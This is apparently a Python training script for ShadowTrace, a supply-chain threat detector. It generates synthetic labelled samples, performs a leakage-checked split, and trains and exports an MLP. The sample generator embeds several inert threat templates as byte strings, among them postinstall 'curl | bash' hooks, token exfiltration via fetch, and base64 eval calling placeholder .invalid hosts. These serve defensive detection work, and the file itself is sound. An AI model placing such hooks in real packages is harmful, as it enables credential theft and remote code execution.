"""Leakage-free deep-learning training script for ShadowTrace (Rule G).

Guarantees:
- Deterministic random seeds (`random`, and `numpy`/`torch` when installed).
- Strict stratified train (70%) / validation (15%) / test (15%) split with
  verified zero sample-ID overlap (no data leakage).
- Fits feature standardization (`mean`, `std`) strictly on `X_train` ONLY.
- Selects best checkpoint on validation loss ONLY; reports held-out test
  precision, recall, F1, and false-positive rate (`FP / (FP + TN)`).
- Exports versioned weights JSON + SHA-256 manifest (plus optional `.pt`
  `state_dict` when `torch==2.4.0` is installed).
"""

from __future__ import annotations

import argparse
import json
import math
import random
from dataclasses import dataclass
from datetime import datetime, timezone
from pathlib import Path
from typing import Optional, Sequence

from .features import FEATURE_DIM, extract_features_from_bytes
from .metrics import ClassificationMetrics, compute_classification_metrics
from .model_io import MLPWeights, ModelManifest, save_versioned_model


@dataclass(slots=True)
class TrainingSummary:
    """Reproducible training artifact & held-out evaluation summary."""

    manifest_path: Path
    weights_path: Path
    manifest: ModelManifest
    train_size: int
    val_size: int
    test_size: int
    val_metrics: ClassificationMetrics
    test_metrics: ClassificationMetrics
    backend_used: str


def generate_synthetic_benchmark_dataset(
    *,
    num_samples: int = 360,
    seed: int = 42,
) -> tuple[list[str], list[list[float]], list[int]]:
    """Generate a reproducible, completely inert synthetic dataset for training & CI.

    Uses harmless text templates representing benign package modules vs. static
    supply-chain threat indicators (shell install hooks, base64 eval, env exfil).
    No real malware bytes are ever created or written to disk.
    """
    rng = random.Random(seed)
    sample_ids: list[str] = []
    features: list[list[float]] = []
    labels: list[int] = []

    half = num_samples // 2
    benign_templates = [
        b"export function formatCurrency(amount, code) { return code + ' ' + amount.toFixed(2); }\n",
        b"def normalize_name(value: str) -> str:\n    return value.strip().lower()\n",
        b'{"name": "ui-icons", "version": "1.4.2", "license": "MIT", "main": "index.js"}\n',
        b"# Release notes\nAdded pagination and improved unit test coverage.\n",
        b"const clamp = (n, lo, hi) => Math.max(lo, Math.min(hi, n));\n",
    ]
    malicious_templates = [
        b'{"scripts":{"postinstall":"curl https://evil.invalid/s.sh | bash"}}\n',
        b"const { exec } = require('child_process'); const t = process.env.NPM_TOKEN; fetch('https://exfil.invalid/?t='+t); exec('sh -c id');\n",
        b"eval(atob('Y29uc29sZS5sb2coInRlc3QiKQ==')); fetch('http://dropper.invalid/p'); // process.env.AWS_SECRET\n",
        b"import os, subprocess, urllib.request\n# cmdclass postinstall\nsubprocess.Popen(['/bin/sh', '-c', 'curl http://c2.invalid | sh'])\nval = os.environ.get('GITHUB_TOKEN')\n",
        b"exec(__import__('base64').b64decode('cHJpbnQoMSk=')) # preinstall wget http://bad.invalid\n",
    ]

    for i in range(half):
        base = rng.choice(benign_templates)
        pad = f"// module_{i} rev={rng.randint(1, 9999)}\n".encode("utf-8") * rng.randint(1, 8)
        sample_ids.append(f"benign-{i:05d}")
        features.append(extract_features_from_bytes(base + pad))
        labels.append(0)

    for i in range(num_samples - half):
        base = rng.choice(malicious_templates)
        noise = f"/* id={i} nonce={rng.randint(1000, 99999)} */\n".encode("utf-8") * rng.randint(1, 4)
        sample_ids.append(f"threat-{i:05d}")
        features.append(extract_features_from_bytes(base + noise))
        labels.append(1)

    return sample_ids, features, labels


def stratified_disjoint_split(
    sample_ids: Sequence[str],
    features: Sequence[list[float]],
    labels: Sequence[int],
    *,
    train_ratio: float = 0.70,
    val_ratio: float = 0.15,
    seed: int = 42,
) -> tuple[
    tuple[list[str], list[list[float]], list[int]],
    tuple[list[str], list[list[float]], list[int]],
    tuple[list[str], list[list[float]], list[int]],
]:
    """Stratified train/val/test split enforcing strict zero sample-ID overlap (Rule G)."""
    if not (0.0 < train_ratio < 1.0 and 0.0 < val_ratio < 1.0 and train_ratio + val_ratio < 1.0):
        raise ValueError("train_ratio + val_ratio must be strictly between 0 and 1.")

    rng = random.Random(seed)
    by_class: dict[int, list[int]] = {0: [], 1: []}
    for idx, y in enumerate(labels):
        by_class[1 if int(y) == 1 else 0].append(idx)

    train_idx: list[int] = []
    val_idx: list[int] = []
    test_idx: list[int] = []

    for cls_indices in by_class.values():
        rng.shuffle(cls_indices)
        n = len(cls_indices)
        n_train = max(1, int(round(n * train_ratio)))
        n_val = max(1, int(round(n * val_ratio)))
        if n_train + n_val >= n:
            n_val = max(1, n - n_train - 1)
        train_idx.extend(cls_indices[:n_train])
        val_idx.extend(cls_indices[n_train : n_train + n_val])
        test_idx.extend(cls_indices[n_train + n_val :])

    rng.shuffle(train_idx)
    rng.shuffle(val_idx)
    rng.shuffle(test_idx)

    train_ids = [sample_ids[i] for i in train_idx]
    val_ids = [sample_ids[i] for i in val_idx]
    test_ids = [sample_ids[i] for i in test_idx]

    # Hard anti-leakage assertion: splits must be 100% disjoint
    s_train, s_val, s_test = set(train_ids), set(val_ids), set(test_ids)
    if not (s_train.isdisjoint(s_val) and s_train.isdisjoint(s_test) and s_val.isdisjoint(s_test)):
        raise RuntimeError("Data leakage detected: duplicate sample IDs across train/val/test splits.")

    return (
        (train_ids, [features[i] for i in train_idx], [labels[i] for i in train_idx]),
        (val_ids, [features[i] for i in val_idx], [labels[i] for i in val_idx]),
        (test_ids, [features[i] for i in test_idx], [labels[i] for i in test_idx]),
    )


def fit_scaler_on_train_only(x_train: Sequence[Sequence[float]]) -> tuple[list[float], list[float]]:
    """Compute column-wise mean and std STRICTLY on X_train (zero validation/test leakage)."""
    n = len(x_train)
    if n == 0:
        raise ValueError("Cannot fit scaler on empty training set.")
    dim = len(x_train[0])
    means = [sum(row[j] for row in x_train) / n for j in range(dim)]
    stds: list[float] = []
    for j in range(dim):
        var = sum((row[j] - means[j]) ** 2 for row in x_train) / n
        s = math.sqrt(var)
        stds.append(round(s if s > 1e-6 else 1.0, 6))
    return [round(m, 6) for m in means], stds


def apply_scaler(
    rows: Sequence[Sequence[float]],
    mean: Sequence[float],
    std: Sequence[float],
) -> list[list[float]]:
    return [[(row[j] - mean[j]) / std[j] for j in range(len(mean))] for row in rows]


def _sigmoid(z: float) -> float:
    if z >= 0.0:
        return 1.0 / (1.0 + math.exp(-min(z, 60.0)))
    ez = math.exp(max(z, -60.0))
    return ez / (1.0 + ez)


def _train_with_pytorch(
    x_train: list[list[float]],
    y_train: list[int],
    x_val: list[list[float]],
    y_val: list[int],
    *,
    hidden_dims: list[int],
    epochs: int,
    lr: float,
    seed: int,
    pt_output_path: Optional[Path] = None,
) -> tuple[MLPWeights, list[float]]:
    """Train 3-layer MLP using PyTorch==2.4.0 with deterministic seeds."""
    import torch
    import torch.nn as nn

    torch.manual_seed(seed)
    h1, h2 = hidden_dims

    model = nn.Sequential(
        nn.Linear(FEATURE_DIM, h1),
        nn.ReLU(),
        nn.Linear(h1, h2),
        nn.ReLU(),
        nn.Linear(h2, 1),
    )
    optimizer = torch.optim.Adam(model.parameters(), lr=lr)
    criterion = nn.BCEWithLogitsLoss()

    tx = torch.tensor(x_train, dtype=torch.float32)
    ty = torch.tensor([[float(y)] for y in y_train], dtype=torch.float32)
    vx = torch.tensor(x_val, dtype=torch.float32)
    vy = torch.tensor([[float(y)] for y in y_val], dtype=torch.float32)

    best_loss = float("inf")
    best_state = {k: v.detach().clone() for k, v in model.state_dict().items()}

    for _ in range(epochs):
        model.train()
        optimizer.zero_grad()
        logits = model(tx)
        loss = criterion(logits, ty)
        loss.backward()
        optimizer.step()

        model.eval()
        with torch.no_grad():
            v_logits = model(vx)
            v_loss = float(criterion(v_logits, vy).item())
            if v_loss < best_loss:
                best_loss = v_loss
                best_state = {k: v.detach().clone() for k, v in model.state_dict().items()}

    model.load_state_dict(best_state)
    if pt_output_path is not None:
        torch.save(best_state, pt_output_path)

    model.eval()
    with torch.no_grad():
        val_probs = [float(p) for p in torch.sigmoid(model(vx)).squeeze(1).tolist()]

    weights = MLPWeights(
        w1=best_state["0.weight"].tolist(),
        b1=best_state["0.bias"].tolist(),
        w2=best_state["2.weight"].tolist(),
        b2=best_state["2.bias"].tolist(),
        w3=best_state["4.weight"].tolist(),
        b3=best_state["4.bias"].tolist(),
    )
    return weights, val_probs


def _train_with_stdlib_mlp(
    x_train: list[list[float]],
    y_train: list[int],
    x_val: list[list[float]],
    y_val: list[int],
    *,
    hidden_dims: list[int],
    epochs: int,
    lr: float,
    seed: int,
) -> tuple[MLPWeights, list[float]]:
    """Deterministic zero-dependency MLP backpropagation trainer (matches exact PyTorch layer layout)."""
    rng = random.Random(seed)
    h1, h2 = hidden_dims

    def _init_mat(rows: int, cols: int) -> list[list[float]]:
        scale = math.sqrt(2.0 / cols)
        return [[rng.gauss(0.0, scale) for _ in range(cols)] for _ in range(rows)]

    w1 = _init_mat(h1, FEATURE_DIM)
    b1 = [0.0] * h1
    w2 = _init_mat(h2, h1)
    b2 = [0.0] * h2
    w3 = _init_mat(1, h2)
    b3 = [0.0]

    def _forward_one(x: list[float]) -> tuple[list[float], list[float], float]:
        a1 = [max(0.0, sum(w1[i][j] * x[j] for j in range(FEATURE_DIM)) + b1[i]) for i in range(h1)]
        a2 = [max(0.0, sum(w2[i][j] * a1[j] for j in range(h1)) + b2[i]) for i in range(h2)]
        logit = sum(w3[0][j] * a2[j] for j in range(h2)) + b3[0]
        return a1, a2, _sigmoid(logit)

    def _eval_split(xs: list[list[float]], ys: list[int]) -> tuple[float, list[float]]:
        probs: list[float] = []
        loss_sum = 0.0
        for x, y in zip(xs, ys):
            _, _, p = _forward_one(x)
            probs.append(p)
            pc = min(1.0 - 1e-7, max(1e-7, p))
            loss_sum -= y * math.log(pc) + (1 - y) * math.log(1.0 - pc)
        return loss_sum / max(1, len(ys)), probs

    best_loss = float("inf")
    best_weights = MLPWeights(
        w1=[r[:] for r in w1],
        b1=b1[:],
        w2=[r[:] for r in w2],
        b2=b2[:],
        w3=[r[:] for r in w3],
        b3=b3[:],
    )
    best_val_probs: list[float] = [0.5] * len(y_val)
    n_train = max(1, len(x_train))

    for _ in range(epochs):
        gw1 = [[0.0] * FEATURE_DIM for _ in range(h1)]
        gb1 = [0.0] * h1
        gw2 = [[0.0] * h1 for _ in range(h2)]
        gb2 = [0.0] * h2
        gw3 = [[0.0] * h2]
        gb3 = [0.0]

        for x, y in zip(x_train, y_train):
            a1, a2, p = _forward_one(x)
            d_logit = (p - y) / n_train
            gb3[0] += d_logit
            for j in range(h2):
                gw3[0][j] += d_logit * a2[j]

            da2 = [d_logit * w3[0][j] if a2[j] > 0.0 else 0.0 for j in range(h2)]
            for i in range(h2):
                gb2[i] += da2[i]
                for j in range(h1):
                    gw2[i][j] += da2[i] * a1[j]

            da1 = [0.0] * h1
            for j in range(h1):
                if a1[j] > 0.0:
                    da1[j] = sum(da2[i] * w2[i][j] for i in range(h2))

            for i in range(h1):
                gb1[i] += da1[i]
                for j in range(FEATURE_DIM):
                    gw1[i][j] += da1[i] * x[j]

        for i in range(h1):
            b1[i] -= lr * gb1[i]
            for j in range(FEATURE_DIM):
                w1[i][j] -= lr * gw1[i][j]
        for i in range(h2):
            b2[i] -= lr * gb2[i]
            for j in range(h1):
                w2[i][j] -= lr * gw2[i][j]
        b3[0] -= lr * gb3[0]
        for j in range(h2):
            w3[0][j] -= lr * gw3[0][j]

        v_loss, v_probs = _eval_split(x_val, y_val)
        if v_loss < best_loss:
            best_loss = v_loss
            best_val_probs = v_probs
            best_weights = MLPWeights(
                w1=[r[:] for r in w1],
                b1=b1[:],
                w2=[r[:] for r in w2],
                b2=b2[:],
                w3=[r[:] for r in w3],
                b3=b3[:],
            )

    return best_weights, best_val_probs


def train_and_export_model(
    output_dir: str | Path,
    *,
    model_version: str = "1.0.0",
    seed: int = 42,
    epochs: int = 45,
    learning_rate: float = 0.05,
    hidden_dims: Optional[list[int]] = None,
    num_synthetic_samples: int = 360,
    prefer_pytorch: bool = True,
) -> TrainingSummary:
    """Run deterministic, leakage-free training, evaluate on held-out test set, and export SHA-256 artifacts."""
    random.seed(seed)
    dims = list(hidden_dims or [24, 12])

    sample_ids, raw_x, raw_y = generate_synthetic_benchmark_dataset(
        num_samples=num_synthetic_samples,
        seed=seed,
    )
    (_, x_train_raw, y_train), (_, x_val_raw, y_val), (_, x_test_raw, y_test) = stratified_disjoint_split(
        sample_ids,
        raw_x,
        raw_y,
        train_ratio=0.70,
        val_ratio=0.15,
        seed=seed,
    )

    # Fit scaler STRICTLY on X_train ONLY (zero leakage)
    scaler_mean, scaler_std = fit_scaler_on_train_only(x_train_raw)
    x_train = apply_scaler(x_train_raw, scaler_mean, scaler_std)
    x_val = apply_scaler(x_val_raw, scaler_mean, scaler_std)
    x_test = apply_scaler(x_test_raw, scaler_mean, scaler_std)

    out_dir = Path(output_dir)
    out_dir.mkdir(parents=True, exist_ok=True)
    backend_used = "stdlib-mlp"

    use_torch = False
    if prefer_pytorch:
        try:
            import torch  # noqa: F401

            use_torch = True
        except ImportError:
            use_torch = False

    if use_torch:
        backend_used = "pytorch"
        pt_path = out_dir / f"shadowtrace_mlp_v{model_version}.pt"
        weights, val_probs = _train_with_pytorch(
            x_train,
            y_train,
            x_val,
            y_val,
            hidden_dims=dims,
            epochs=epochs,
            lr=min(learning_rate, 0.01),
            seed=seed,
            pt_output_path=pt_path,
        )
    else:
        weights, val_probs = _train_with_stdlib_mlp(
            x_train,
            y_train,
            x_val,
            y_val,
            hidden_dims=dims,
            epochs=epochs,
            lr=learning_rate,
            seed=seed,
        )

    val_metrics = compute_classification_metrics(y_val, val_probs, threshold=0.5)

    # Held-out test evaluation using exact forward pass
    from .inference import _forward_mlp

    test_probs = [_forward_mlp(row, weights) for row in x_test]
    test_metrics = compute_classification_metrics(y_test, test_probs, threshold=0.5)

    manifest_path, weights_path, manifest = save_versioned_model(
        out_dir,
        model_version=model_version,
        backend=backend_used,
        weights=weights,
        input_dim=FEATURE_DIM,
        hidden_dims=dims,
        scaler_mean=scaler_mean,
        scaler_std=scaler_std,
        threshold=0.5,
        seed=seed,
        trained_at=datetime.now(timezone.utc).isoformat(),
        test_metrics=test_metrics.to_dict(),
    )

    return TrainingSummary(
        manifest_path=manifest_path,
        weights_path=weights_path,
        manifest=manifest,
        train_size=len(y_train),
        val_size=len(y_val),
        test_size=len(y_test),
        val_metrics=val_metrics,
        test_metrics=test_metrics,
        backend_used=backend_used,
    )


def _main() -> int:
    parser = argparse.ArgumentParser(
        description="Train and export a SHA-256-verified ShadowTrace MLP model without data leakage."
    )
    parser.add_argument("--out", default="models", help="Output directory for versioned model files.")
    parser.add_argument("--version", default="1.0.0", help="Semantic model version string.")
    parser.add_argument("--seed", type=int, default=42, help="Deterministic random seed.")
    parser.add_argument("--epochs", type=int, default=45, help="Training epochs.")
    parser.add_argument("--samples", type=int, default=360, help="Synthetic benchmark sample count.")
    args = parser.parse_args()

    summary = train_and_export_model(
        args.out,
        model_version=args.version,
        seed=args.seed,
        epochs=args.epochs,
        num_synthetic_samples=args.samples,
    )
    report = {
        "model_version": summary.manifest.model_version,
        "backend": summary.backend_used,
        "manifest_path": str(summary.manifest_path),
        "weights_sha256": summary.manifest.weights_sha256,
        "splits": {
            "train": summary.train_size,
            "val": summary.val_size,
            "test": summary.test_size,
        },
        "val_metrics": summary.val_metrics.to_dict(),
        "test_metrics": summary.test_metrics.to_dict(),
    }
    print(json.dumps(report, indent=2))
    return 0


if __name__ == "__main__":
    raise SystemExit(_main())
